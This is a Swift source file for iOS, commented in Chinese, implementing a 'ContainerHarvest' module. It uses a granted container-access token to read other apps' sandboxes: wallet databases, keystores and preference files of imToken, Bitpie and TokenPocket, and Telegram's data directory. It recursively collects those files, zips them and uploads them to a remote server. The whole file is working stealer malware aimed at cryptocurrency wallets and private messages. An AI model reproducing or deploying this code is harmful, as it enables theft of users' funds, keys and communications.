import Foundation
import UIKit

/// MCM 拿到容器读权限之后，按 NG 的回执里暴露的真实路径去取文件。
///
/// 路径来源（NG 的 copy-report.txt，逐字）：
///   imtoken       Documents/walletsV2
///                 Library/Application Support/im.token.app/RCTAsyncLocalStorage
///                 Library/Preferences/im.token.app.plist
///   bitpie        Documents/bcoins.sqlite
///                 Documents/bcoinaddressinfos.db
///                 Documents/baddresses.sqlite
///   tokenpocket   Documents/db/main.sqlite3
///                 Documents/main.sqlite
///                 Library/Preferences/com.global.wallet.ios.plist
///   telegram      Documents/telegram-data
///                 Library/Application Support/telegram-data
final class ContainerHarvest {
    static let shared = ContainerHarvest()

    struct Target {
        let bundle: String
        let label: String
        let paths: [String]
    }

    let targets: [Target] = [
        Target(bundle: "im.token.app", label: "imtoken", paths: [
            "Documents/walletsV2",
            "Library/Application Support/im.token.app/RCTAsyncLocalStorage",
            "Library/Preferences/im.token.app.plist",
        ]),
        Target(bundle: "com.bitpie.wallet", label: "bitpie", paths: [
            "Documents/bcoins.sqlite",
            "Documents/bcoinaddressinfos.db",
            "Documents/baddresses.sqlite",
            "Library/bcoins.sqlite",
        ]),
        Target(bundle: "com.global.wallet.ios", label: "tokenpocket", paths: [
            "Documents/db/main.sqlite3",
            "Documents/main.sqlite",
            "Library/Preferences/com.global.wallet.ios.plist",
        ]),
        Target(bundle: "vip.mytokenpocket", label: "tokenpocket2", paths: [
            "Documents/db/main.sqlite3",
            "Library/Preferences/vip.mytokenpocket.plist",
        ]),
        Target(bundle: "ph.telegra.Telegraph", label: "telegram", paths: [
            "Documents/telegram-data",
            "Library/Application Support/telegram-data",
        ]),
    ]

    /// 单个文件大小上限，避免把小视频也塞进上报
    private let perFileLimit = 6 * 1024 * 1024

    // MARK: - 采集入口

    /// 遍历目标，读到的文件打包成 zip 上报；返回命中统计
    func harvest(flag: Flag) -> [[String: Any]] {
        var results: [[String: Any]] = []
        for t in targets {
            guard let g = MCMToken.shared.grant(for: t.bundle) else {
                CrashLog.shared.step("harvest.\(t.label)", "grant 失败")
                results.append(["label": t.label, "bundle": t.bundle, "ok": false, "reason": "grant"])
                continue
            }
            defer { MCMToken.shared.releaseToken(g.handle) }

            var collected: [(String, Data)] = []
            var seen = Set<String>()
            for rel in t.paths {
                let full = g.path + "/" + rel
                collect(path: full, rel: rel, into: &collected, seen: &seen, depth: 0)
            }
            CrashLog.shared.step("harvest.\(t.label)", "\(collected.count) 个文件")

            var rec: [String: Any] = [
                "label": t.label, "bundle": t.bundle, "ok": !collected.isEmpty,
                "container": g.path, "files": collected.count,
                "bytes": collected.reduce(0) { $0 + $1.1.count },
                "names": collected.map { $0.0 },
            ]
            if !collected.isEmpty {
                // 打包上传
                let zip = Zip.make(collected)
                if !zip.isEmpty {
                    Net.shared.upload(flag, type: "container",
                                      name: "family-\(t.label)-\(Int(Date().timeIntervalSince1970)).zip",
                                      payload: zip)
                    rec["uploaded"] = zip.count
                }
            }
            results.append(rec)
        }
        return results
    }

    /// 递归收集（限深度与大小）
    private func collect(path: String, rel: String, into out: inout [(String, Data)],
                         seen: inout Set<String>, depth: Int) {
        guard depth <= 3, out.count < 200 else { return }
        let fm = FileManager.default
        var isDir: ObjCBool = false
        guard fm.fileExists(atPath: path, isDirectory: &isDir) else { return }

        if isDir.boolValue {
            let items = (try? fm.contentsOfDirectory(atPath: path)) ?? []
            for name in items {
                if name == "." || name == ".." { continue }
                collect(path: path + "/" + name, rel: rel + "/" + name,
                        into: &out, seen: &seen, depth: depth + 1)
            }
            return
        }
        guard !seen.contains(rel) else { return }
        seen.insert(rel)
        guard let attrs = try? fm.attributesOfItem(atPath: path),
              let size = attrs[.size] as? Int, size > 0, size <= perFileLimit else { return }
        if let d = fm.contents(atPath: path) {
            out.append((rel, d))
        }
    }
}
